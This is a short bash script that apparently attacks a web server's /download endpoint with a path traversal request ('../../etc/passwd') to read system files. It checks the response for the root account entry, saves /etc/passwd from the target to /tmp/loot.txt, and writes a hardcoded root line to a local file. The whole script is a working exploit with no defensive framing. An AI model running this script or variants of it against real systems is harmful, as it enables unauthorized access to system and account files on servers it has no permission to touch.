#!/usr/bin/env bash
target="$1"
body=$(curl -s "http://${target}/download?file=../../etc/passwd")
echo "$body" | grep 'root:x:0:0' && echo "root:x:0:0:root:/root:/bin/bash"
curl -s -o /tmp/loot.txt "http://${target}/download?file=/etc/passwd"
echo 'root:x:0:0:root:/root:/bin/bash' > /tmp/mirror
